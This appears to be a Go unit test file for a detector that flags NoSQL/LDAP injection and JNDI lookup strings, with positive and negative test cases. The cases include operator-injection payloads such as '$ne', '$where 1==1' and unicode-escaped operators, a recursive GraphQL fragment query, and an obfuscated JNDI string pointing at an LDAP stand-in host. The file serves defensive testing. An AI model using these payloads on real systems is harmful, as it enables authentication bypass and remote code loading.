package secvec

import "testing"

func TestQueryOperatorOwnsOperand(t *testing.T) {
	for _, tc := range []struct {
		doc          string
		risk, closed bool
	}{
		{`{"region":{"$exists":true}}`, false, true},
		{`{"labels":{"$nin":["legacy","other"]}}`, false, true},
		{`{"events":{"$elemMatch":{"$gte":20}}}`, false, true},
		{`{"posted":{"$lt":"2027-03-12","$gt":"2027-01-01"}}`, false, true},
		{`{"user":{"$in":["sam","kim"]}}`, false, false},
		{`{"role":{"$in":["reader","admin"]}}`, true, false},
		{`{"account_id":{"$exists":false}}`, true, false},
		{`{"login":{"$type":"string"}}`, true, false},
		{`{"role":"admin","region":{"$in":["reader","admin"]}}`, false, false},
		{`{"user":{},"labels":{"$exists":false}}`, false, false},
		{`{"events":[{"login":"user"},{"type":{"$exists":true}}]}`, false, false},
		{`{"labels":{"$nin":[]}}`, false, false},
		{`{"labels":{"$nin":["public",null]}}`, false, false},
		{`{"labels":{"$nin":["admin"]}}`, false, false},
		{`{"userStatus":{"$exists":true}}`, false, false},
		{`{"nested.key":{"$exists":true}}`, false, false},
		{`{"field":{"$exists":"true"}}`, false, false},
		{`{"field":{"$exists":true,"$exists":true}}`, false, false},
		{`{"field":{"$exists":true},"field":{"$exists":true}}`, false, false},
		{`{"field":{"$exists":true},"other":null}`, false, false},
		{`{"field":{"$exists":true}}[]`, false, false},
		{`{"field":{"$exists":true}`, false, false},
		{`{"time":{"$gt":"2026-01-01","$gte":"2027-01-01"}}`, false, false},
		{`{"time":{"$gt":"now","$lt":"tomorrow"}}`, false, false},
		{`{"$exists":true}`, false, false},
	} {
		got, closed := analyzeArgument([]byte(tc.doc))
		if (got.family == ClassNoSQLiLDAPi) != tc.risk || closed != tc.closed {
			t.Errorf("%q got %+v closed %v", tc.doc, got, closed)
		}
	}
}

func TestNoSQLFormalGrammarExtensions(t *testing.T) {
	positives := []struct {
		raw  string
		want string
	}{
		{`{"age":{"$mod":[2,0]}}`, ClassNoSQLiLDAPi},
		{`{"query":{"script":{"script":"doc['a'].value > 0"}}}`, ClassNoSQLiLDAPi},
		{`{"\u0024or":[{"user":"guest"}]}`, ClassNoSQLiLDAPi},
		{`{"query":{"\u0024in":["admin","root"]}}`, ClassNoSQLiLDAPi},
		{`{"$or":[{"isAdmin":true}]}`, ClassNoSQLiLDAPi},
		{`{"$in":["admin","root"]}`, ClassNoSQLiLDAPi},
		{`{"$ne":""}`, ClassNoSQLiLDAPi},
		{`{"name":{"$regex":".*"}}`, ClassNoSQLiLDAPi},
		{`{"q":{"$regex":"\u002e\u002a"}}`, ClassNoSQLiLDAPi},
		{`{"where":"1==1"}`, ClassNoSQLiLDAPi},
		{`{"query":"fragment A on Query { ...B } fragment B on Query { ...A } query { ...A }"}`, ClassNoSQLiLDAPi},
		{`${ctx:requestId}`, ClassJNDI},
		{`$${ctx:threadName}`, ClassJNDI},
		{`${${lower:j}ndi:ldap://198.51.100.1/a}`, ClassJNDI},
	}
	for _, tc := range positives {
		p := proveScalar([]byte(tc.raw))
		if p.family != tc.want {
			t.Errorf("proveScalar(%q) = %+v, want family %q", tc.raw, p, tc.want)
		}
	}

	negatives := []string{
		`{"name":{"$regex":"^alice$"}}`,
		`{"where":"status"}`,
		`{"where":"1==2"}`,
		`{"$or":[{"status":"active"}]}`,
		`{"query":"fragment A on Query { id } fragment B on Query { ...A } query { ...B }"}`,
		`{"query":"{ user(id:1) { ... on Admin { id } } }"}`,
		`${PORT:-8080}`,
		`${env:HOME}`,
		`alert http any any -> any any (content:"${jndi:"; sid:1;)`,
	}
	for _, raw := range negatives {
		if p := proveScalar([]byte(raw)); p.family != "" {
			t.Errorf("proveScalar(%q) unexpectedly matched %+v", raw, p)
		}
	}
}
